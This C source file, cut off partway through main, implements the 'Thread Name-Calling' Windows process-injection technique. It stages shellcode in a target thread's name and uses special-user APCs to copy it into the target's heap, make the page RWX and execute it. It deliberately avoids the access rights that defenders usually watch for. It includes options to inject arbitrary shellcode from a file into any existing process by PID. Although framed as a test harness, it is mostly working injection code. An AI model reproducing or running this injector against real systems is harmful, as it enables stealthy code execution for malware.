/*
 * Technique 9: Thread Name-Calling
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *     (no PROCESS_VM_WRITE and no PROCESS_CREATE_THREAD)
 *   OpenThread(THREAD_SET_CONTEXT | THREAD_SET_LIMITED_INFORMATION | ...)
 *   NtSetInformationThread(ThreadNameInformation) with a custom UNICODE_STRING
 *     -> stores the raw payload bytes in the kernel thread name (_ETHREAD).
 *   NtQueueApcThreadEx2(SPECIAL_USER_APC) -> kernelbase!GetThreadDescription(
 *       NtCurrentThread(), scratch_ptr) on the same target thread
 *     -> GetThreadDescription allocates a heap buffer in the target, copies
 *        the thread name into it, and writes the pointer to scratch_ptr.
 *   ReadProcessMemory(scratch_ptr) -> remote_payload_ptr, validate contents.
 *   VirtualProtectEx(remote_payload_ptr, ..., PAGE_EXECUTE_READWRITE)
 *     -> the buffer is a shared heap allocation, so the page is made RWX.
 *   NtQueueApcThreadEx2(SPECIAL_USER_APC) -> remote_payload_ptr (fallback
 *     QueueUserAPC2 for the execution APC if NtQueueApcThreadEx2 fails).
 *   After payload completion restore the heap page protection, clear the
 *   thread name, and queue RtlFreeHeap for the heap buffer when safe.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for staging/execution/verification (default 5000)
 *   --thread-id <tid>     use this existing target thread for staging and execution
 *   --scratch-offset <h>  unused PEB offset for the GetThreadDescription out-pointer
 *                         (default 0x340)
 *   --scratch-alloc       use a disposable VirtualAllocEx slot instead of a PEB offset
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: sleep (default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define DEFAULT_SCRATCH_OFFSET  0x340ULL
#define SETTLE_MS               100
#define VICTIM_SLEEP_SLICE_MS   50
#define MAX_THREAD_NAME_LEN     0xFFFEu
#define THREAD_NAME_INFO_CLASS  0x26u
#define THREAD_IS_TERMINATED_CLASS 20u
#define THREAD_SUSPEND_COUNT_CLASS 35u
#define PEB_PROCESS_HEAP_OFFSET 0x30ULL

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC
#define QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC 0x00000001
#endif

#ifndef THREAD_SET_LIMITED_INFORMATION
#define THREAD_SET_LIMITED_INFORMATION 0x0400
#endif

#ifndef THREAD_ENTRY_SUSPENDED
#define THREAD_ENTRY_SUSPENDED 0x00000001
#endif

typedef NTSTATUS (NTAPI *pNtSetInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength);

typedef NTSTATUS (NTAPI *pNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
    HANDLE ProcessHandle,
    PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS (NTAPI *pNtQueueApcThreadEx2)(
    HANDLE ThreadHandle,
    HANDLE ReserveHandle,
    ULONG ApcFlags,
    PVOID ApcRoutine,
    PVOID ApcArgument1,
    PVOID ApcArgument2,
    PVOID ApcArgument3);

typedef BOOL (WINAPI *pQueueUserAPC2)(
    PAPCFUNC ApcRoutine,
    HANDLE Thread,
    ULONG_PTR Data,
    ULONG Flags);

typedef HRESULT (WINAPI *pGetThreadDescription)(
    HANDLE hThread,
    PWSTR *ppszThreadDescription);

typedef enum {
    VICTIM_MODE_SLEEP = 0
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";

static pNtSetInformationThread g_pNtSetInformationThread = NULL;
static pNtQueryInformationThread g_pNtQueryInformationThread = NULL;
static pNtQueryInformationProcess g_pNtQueryInformationProcess = NULL;
static pNtQueueApcThreadEx2 g_pNtQueueApcThreadEx2 = NULL;
static pQueueUserAPC2 g_pQueueUserAPC2 = NULL;
static pGetThreadDescription g_pGetThreadDescription = NULL;
static PVOID g_pRtlFreeHeap = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--thread-id TID] [--scratch-offset HEX] [--scratch-alloc]\n"
        "       %*s [--victim-mode sleep] [--keep-victim]\n"
        "\n"
        "mechanism:\n"
        "  Thread Name-Calling: stage the payload as a kernel thread name with\n"
        "  NtSetInformationThread(ThreadNameInformation), then queue a special-user\n"
        "  APC to kernelbase!GetThreadDescription on the same thread so the target\n"
        "  allocates and copies the thread name into its own heap. The returned\n"
        "  pointer is read from an unused PEB offset (default 0x340) or a disposable\n"
        "  VirtualAllocEx slot (--scratch-alloc). The heap page is made RWX with\n"
        "  VirtualProtectEx and the payload is executed by a second special-user APC\n"
        "  (NtQueueApcThreadEx2, or QueueUserAPC2 fallback for the execution APC).\n"
        "  PROCESS_VM_WRITE and PROCESS_CREATE_THREAD are never requested.\n"
        "preconditions:\n"
        "  Windows 10 1607+ (thread descriptions) and Windows 11/Server 2022+ or a\n"
        "  build exporting NtQueueApcThreadEx2 (special-user APC); x64 target with a\n"
        "  non-suspended, non-terminated thread openable with THREAD_SET_CONTEXT |\n"
        "  THREAD_SET_LIMITED_INFORMATION that returns to user mode periodically.\n"
        "  Process must allow PROCESS_VM_OPERATION | PROCESS_VM_READ |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE. Payload must be <= 0xFFFE bytes\n"
        "  and should return cleanly (or be exit_error).\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode sleep (default) loops in 50 ms Sleep slices so its main\n"
        "  thread returns to user mode for special-user APC delivery.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID]. Without --thread-id the injector picks the\n"
        "  first non-terminated/non-suspended thread it can open. Use --thread-id\n"
        "  for a known thread that returns to user mode. The injector validates the\n"
        "  thread, stages via GetThreadDescription, and fails cleanly on --timeout\n"
        "  if the APC is not delivered. Use --scratch-alloc if the PEB offset may\n"
        "  not be unused on the target Windows build.\n"
        "cleanup:\n"
        "  after execution the heap page protection is restored, the thread name is\n"
        "  cleared, and RtlFreeHeap is queued for the target heap buffer. Handles\n"
        "  are closed; spawned victims are terminated unless --keep-victim.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE h_k32   = GetModuleHandleW(L"kernel32.dll");
    HMODULE h_kbase = GetModuleHandleW(L"kernelbase.dll");

    if (h_ntdll) {
        g_pNtSetInformationThread =
            (pNtSetInformationThread)(void *)GetProcAddress(h_ntdll, "NtSetInformationThread");
        g_pNtQueryInformationThread =
            (pNtQueryInformationThread)(void *)GetProcAddress(h_ntdll, "NtQueryInformationThread");
        g_pNtQueryInformationProcess =
            (pNtQueryInformationProcess)(void *)GetProcAddress(h_ntdll, "NtQueryInformationProcess");
        g_pNtQueueApcThreadEx2 =
            (pNtQueueApcThreadEx2)(void *)GetProcAddress(h_ntdll, "NtQueueApcThreadEx2");
        if (!g_pNtQueueApcThreadEx2) {
            g_pNtQueueApcThreadEx2 =
                (pNtQueueApcThreadEx2)(void *)GetProcAddress(h_ntdll, "ZwQueueApcThreadEx2");
        }
        g_pRtlFreeHeap = (PVOID)(void *)GetProcAddress(h_ntdll, "RtlFreeHeap");
    }
    if (h_k32) {
        g_pQueueUserAPC2 = (pQueueUserAPC2)(void *)GetProcAddress(h_k32, "QueueUserAPC2");
        g_pGetThreadDescription =
            (pGetThreadDescription)(void *)GetProcAddress(h_k32, "GetThreadDescription");
    }
    if (!g_pGetThreadDescription && h_kbase) {
        g_pGetThreadDescription =
            (pGetThreadDescription)(void *)GetProcAddress(h_kbase, "GetThreadDescription");
    }
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static void drain_output(HANDLE h, char *buf, size_t cap, size_t *len)
{
    for (;;) {
        DWORD avail = 0;
        DWORD rd = 0;
        DWORD want;
        if (!h || !PeekNamedPipe(h, NULL, 0, NULL, &avail, NULL) || avail == 0) {
            break;
        }
        want = (DWORD)(cap - 1 - *len);
        if (want == 0) {
            break;
        }
        if (want > avail) {
            want = avail;
        }
        if (!ReadFile(h, buf + *len, want, &rd, NULL) || rd == 0) {
            break;
        }
        *len += rd;
    }
    if (buf && cap > 0) {
        buf[*len < cap ? *len : cap - 1] = '\0';
    }
}

static BOOL wait_for_output(HANDLE h, const char *needle, DWORD timeout_ms,
                            char *buf, size_t cap, size_t *len)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    for (;;) {
        drain_output(h, buf, cap, len);
        if (strstr(buf, needle) != NULL) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi,
                         HANDLE *stdout_read_out)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    SECURITY_ATTRIBUTES sa;
    HANDLE h_in  = NULL;
    HANDLE h_out_r = NULL;
    HANDLE h_out_w = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;
    const WCHAR *mode_name = victim_mode == VICTIM_MODE_SLEEP ? L"sleep" : L"sleep";

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, mode_name);

    ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    if (!CreatePipe(&h_out_r, &h_out_w, &sa, 0)) {
        fprintf(stderr, "[-] CreatePipe(victim stdout) failed (error %lu)\n", GetLastError());
        return FALSE;
    }
    SetHandleInformation(h_out_r, HANDLE_FLAG_INHERIT, 0);

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out_w != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out_w;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)    CloseHandle(h_in);
    if (h_out_w) CloseHandle(h_out_w);
    if (h_err)   CloseHandle(h_err);
    if (ok) {
        if (stdout_read_out) {
            *stdout_read_out = h_out_r;
        } else {
            CloseHandle(h_out_r);
        }
    } else {
        CloseHandle(h_out_r);
    }

    return ok;
}

static int run_victim(DWORD wait_ms)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;

    /* Short non-alertable sleeps make the main thread return to user mode
     * periodically, which is where special-user APCs are delivered. */
    while (GetTickCount64() < deadline) {
        ULONGLONG now = GetTickCount64();
        ULONGLONG left;
        DWORD slice;
        if (now >= deadline) {
            break;
        }
        left = deadline - now;
        slice = left > VICTIM_SLEEP_SLICE_MS ? VICTIM_SLEEP_SLICE_MS : (DWORD)left;
        Sleep(slice);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static BOOL query_thread_ulong(HANDLE h_thread, ULONG info_class, ULONG *value_out)
{
    ULONG value = 0;
    NTSTATUS status;

    if (!g_pNtQueryInformationThread) {
        return FALSE;
    }
    status = g_pNtQueryInformationThread(h_thread, info_class,
                                         &value, sizeof(value), NULL);
    if (!NT_SUCCESS(status)) {
        return FALSE;
    }
    *value_out = value;
    return TRUE;
}

/* Open a target thread with the access required for thread-description staging
 * (THREAD_SET_LIMITED_INFORMATION) and APC queueing (THREAD_SET_CONTEXT).
 * Terminated/suspended threads are rejected when the query class is available. */
static HANDLE open_target_thread(DWORD tid, int explicit_tid)
{
    HANDLE h;
    ULONG terminated = 0;
    ULONG suspend_count = 0;

    h = OpenThread(THREAD_SET_CONTEXT | THREAD_SET_LIMITED_INFORMATION |
                   THREAD_QUERY_INFORMATION,
                   FALSE, tid);
    if (!h) {
        h = OpenThread(THREAD_SET_CONTEXT | THREAD_SET_LIMITED_INFORMATION, FALSE, tid);
    }
    if (!h) {
        if (explicit_tid) {
            fprintf(stderr, "[-] OpenThread(%lu) failed (error %lu)\n",
                    (unsigned long)tid, GetLastError());
        }
        return NULL;
    }

    if (query_thread_ulong(h, THREAD_IS_TERMINATED_CLASS, &terminated) &&
        terminated != 0) {
        if (explicit_tid) {
            fprintf(stderr, "[-] thread %lu is terminated\n", (unsigned long)tid);
        }
        CloseHandle(h);
        return NULL;
    }
    if (query_thread_ulong(h, THREAD_SUSPEND_COUNT_CLASS, &suspend_count) &&
        suspend_count != 0) {
        if (explicit_tid) {
            fprintf(stderr, "[-] thread %lu is suspended (suspend count %lu)\n",
                    (unsigned long)tid, (unsigned long)suspend_count);
        }
        CloseHandle(h);
        return NULL;
    }
    return h;
}

static int collect_process_threads(DWORD pid, DWORD *tids, int max_tids)
{
    HANDLE snap;
    THREADENTRY32 te;
    BOOL more;
    int count = 0;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateToolhelp32Snapshot failed (error %lu)\n", GetLastError());
        return 0;
    }

    ZeroMemory(&te, sizeof(te));
    te.dwSize = sizeof(te);
    more = Thread32First(snap, &te);
    while (more) {
        if (te.th32OwnerProcessID == pid &&
            !(te.dwFlags & THREAD_ENTRY_SUSPENDED)) {
            if (count < max_tids) {
                tids[count] = te.th32ThreadID;
            }
            count++;
        }
        more = Thread32Next(snap, &te);
    }
    CloseHandle(snap);
    return count;
}

/* Queue a special-user APC. NtQueueApcThreadEx2 carries all three arguments;
 * QueueUserAPC2 can only pass one, so it is only used as a fallback for the
 * final execution APC (all arguments NULL). */
static BOOL queue_special_apc(HANDLE h_thread,
                              PVOID routine,
                              PVOID arg1,
                              PVOID arg2,
                              PVOID arg3,
                              int allow_single_arg_fallback,
                              const char **api_used,
                              NTSTATUS *status_out,
                              DWORD *error_out)
{
    if (api_used) *api_used = NULL;
    if (status_out) *status_out = 0;
    if (error_out) *error_out = 0;

    if (g_pNtQueueApcThreadEx2) {
        NTSTATUS st = g_pNtQueueApcThreadEx2(h_thread, NULL,
                                              QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC,
                                              routine, arg1, arg2, arg3);
        if (NT_SUCCESS(st)) {
            if (api_used) *api_used = "NtQueueApcThreadEx2(SPECIAL_USER_APC)";
            return TRUE;
        }
        if (status_out) *status_out = st;
        if (!allow_single_arg_fallback || arg2 != NULL || arg3 != NULL) {
            return FALSE;
        }
    } else if (!allow_single_arg_fallback) {
        return FALSE;
    }

    if (allow_single_arg_fallback && arg2 == NULL && arg3 == NULL && g_pQueueUserAPC2) {
        if (!g_pQueueUserAPC2((PAPCFUNC)routine, h_thread, (ULONG_PTR)arg1,
                              QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC)) {
            if (error_out) *error_out = GetLastError();
            return FALSE;
        }
        if (api_used) *api_used = "QueueUserAPC2(SPECIAL_USER_APC)";
        return TRUE;
    }
    return FALSE;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_temp_file(DWORD pid, DWORD timeout_ms)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    WCHAR path[MAX_PATH + 64];

    if (!build_temp_file_path(path, sizeof(path) / sizeof(path[0]), pid)) {
        return FALSE;
    }
    for (;;) {
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

/* Poll the scratch slot until GetThreadDescription has written a pointer to a
 * readable buffer containing our payload bytes. Comparing the bytes avoids
 * mistaking pre-existing data in an unused PEB slot for the returned pointer. */
static BOOL wait_for_payload_pointer(HANDLE h_proc,
                                     LPVOID scratch_addr,
                                     const BYTE *sc,
                                     DWORD sc_size,
                                     DWORD timeout_ms,
                                     LPVOID *remote_out)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    BYTE *verify = (BYTE *)malloc(sc_size ? sc_size : 1);
    if (!verify) {
        return FALSE;
    }

    for (;;) {
        ULONG_PTR ptr = 0;
        SIZE_T got = 0;
        if (ReadProcessMemory(h_proc, scratch_addr, &ptr, sizeof(ptr), NULL) &&
            ptr >= 0x10000ULL && ptr <= 0x00007FFFFFFFFFFFULL) {
            if (ReadProcessMemory(h_proc, (LPCVOID)ptr, verify, sc_size, &got) &&
                got == sc_size && memcmp(verify, sc, sc_size) == 0) {
                *remote_out = (LPVOID)ptr;
                free(verify);
                return TRUE;
            }
        }
        if (GetTickCount64() >= deadline) {
            break;
        }
        Sleep(20);
    }
    free(verify);
    return FALSE;
}

static void clear_thread_name(HANDLE h_thread)
{
    UNICODE_STRING empty;
    NTSTATUS st;
    static WCHAR empty_buf[1] = { 0 };

    if (!h_thread || !g_pNtSetInformationThread) {
        return;
    }
    empty.Length = 0;
    empty.MaximumLength = 0;
    empty.Buffer = empty_buf;
    st = g_pNtSetInformationThread(h_thread, THREAD_NAME_INFO_CLASS,
                                   &empty, sizeof(empty));
    if (NT_SUCCESS(st)) {
        printf("[+] cleared thread description\n");
    } else {
        printf("[*] could not clear thread description (status 0x%08lx)\n",
               (unsigned long)st);
    }
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD target_tid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    int scratch_alloc = 0;
    ULONGLONG scratch_offset = DEFAULT_SCRATCH_OFFSET;
    VictimMode victim_mode = VICTIM_MODE_SLEEP;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    HANDLE h_thread = NULL;
    HANDLE h_victim_out = NULL;
    LPVOID scratch_addr = NULL;
    LPVOID remote_buf = NULL;
    int name_set = 0;
    int exec_queued = 0;
    int protection_changed = 0;
    DWORD old_protect = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD wait_res;
    ULONGLONG remote_peb = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "sleep") != 0) {
                fprintf(stderr, "[-] unknown victim mode '%s' (try sleep)\n", m);
                return 2;
            }
            victim_mode = VICTIM_MODE_SLEEP;
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--scratch-offset") == 0 && i + 1 < argc) {
            char *end = NULL;
            scratch_offset = strtoull(argv[++i], &end, 0);
            if (!end || *end != '\0' || scratch_offset > 0xFFF8ULL) {
                fprintf(stderr, "[-] invalid --scratch-offset value\n");
                return 2;
            }
        } else if (strcmp(argv[i], "--scratch-alloc") == 0) {
            scratch_alloc = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode_arg) {
        return run_victim(victim_wait);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 9: Thread Name-Calling\n");

    load_dynamic_apis();

    if (!g_pNtSetInformationThread || !g_pNtQueryInformationProcess ||
        !g_pGetThreadDescription) {
        fprintf(stderr, "[-] required APIs unavailable (NtSetInformationThread/"
                "NtQueryInformationProcess/GetThreadDescription)\n");
        return 1;
    }
    if (!g_pNtQueueApcThreadEx2) {
        fprintf(stderr, "[-] NtQueueApcThreadEx2/ZwQueueApcThreadEx2 not found; "
                "special-user APC staging requires Windows 10 19045+ / Windows 11\n");
        return 1;
    }

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    if (sc_size > MAX_THREAD_NAME_LEN) {
        fprintf(stderr, "[-] payload too large for thread description (%lu > %u bytes)\n",
                (unsigned long)sc_size, (unsigned)MAX_THREAD_NAME_LEN);
        goto cleanup;
    }
    if (sc_size == 0) {
        fprintf(stderr, "[-] empty payload\n");
        goto cleanup;
    }

    printf("[*] required precondition: Windows 10 1607+ thread descriptions, "
           "special-user APC, and a non-suspended target thread returning to user mode\n");

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi, &h_victim_out)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=sleep\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId);
        printf("[*] lab victim precondition: --victim-mode sleep "
               "(loops in %u ms Sleep slices for user-mode returns; test harness only)\n",
               (unsigned)VICTIM_SLEEP_SLICE_MS);
        Sleep(100);
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; thread must return to user mode "
               "(select with --thread-id TID)\n", (unsigned long)target_pid);
    }

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR stale[MAX_PATH + 64];
        if (build_temp_file_path(stale, sizeof(stale) / sizeof(stale[0]), target_pid)) {
            if (DeleteFileW(stale)) {
                printf("[*] removed pre-existing temp marker %ls\n", stale);
            }
        } else {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
    }

    /* 1. OpenProcess WITHOUT PROCESS_VM_WRITE / PROCESS_CREATE_THREAD. */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ |
                         PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_VM_WRITE, no PROCESS_CREATE_THREAD)\n");

    /* 2. Select and validate the target thread. */
    if (target_tid != 0) {
        h_thread = open_target_thread(target_tid, 1);
        if (!h_thread) {
            fprintf(stderr, "[-] target thread selection failed: tid=%lu\n",
                    (unsigned long)target_tid);
            goto cleanup;
        }
        printf("[+] target thread: tid=%lu (validated non-terminated/non-suspended)\n",
               (unsigned long)target_tid);
    } else if (spawned) {
        target_tid = pi.dwThreadId;
        h_thread = open_target_thread(target_tid, 1);
        if (!h_thread) {
            goto cleanup;
        }
        printf("[+] target thread: tid=%lu (spawned victim main thread)\n",
               (unsigned long)target_tid);
    } else {
        DWORD tids[512];
        int count = collect_process_threads(target_pid, tids, 512);
        int limit = count < 512 ? count : 512;
        if (count == 0) {
            fprintf(stderr, "[-] precondition not met: no threads found in pid %lu\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }
        for (i = 0; i < limit; i++) {
            h_thread = open_target_thread(tids[i], 0);
            if (h_thread) {
                target_tid = tids[i];
                break;
            }
        }
        if (!h_thread) {
            fprintf(stderr, "[-] precondition not met: no usable non-suspended thread "
                    "in pid %lu\n", (unsigned long)target_pid);
            goto cleanup;
        }
        printf("[+] target thread: tid=%lu (first usable non-suspended thread of %d)\n",
               (unsigned long)target_tid, count);
    }

    /* 3. Resolve PEB + scratch pointer slot. */
    {
        PROCESS_BASIC_INFORMATION pbi;
        ULONG ret_len = 0;
        NTSTATUS st;
        ZeroMemory(&pbi, sizeof(pbi));
        st = g_pNtQueryInformationProcess(h_proc, ProcessBasicInformation,
                                          &pbi, sizeof(pbi), &ret_len);
        if (!NT_SUCCESS(st) || !pbi.PebBaseAddress) {
            fprintf(stderr, "[-] NtQueryInformationProcess(ProcessBasicInformation) "
                    "failed (status 0x%08lx)\n", (unsigned long)st);
            goto cleanup;
        }
        remote_peb = (ULONGLONG)(ULONG_PTR)pbi.PebBaseAddress;
        printf("[+] remote PEB: 0x%llx\n", (unsigned long long)remote_peb);
    }

    if (scratch_alloc) {
        scratch_addr = VirtualAllocEx(h_proc, NULL, sizeof(ULONG_PTR),
                                      MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!scratch_addr) {
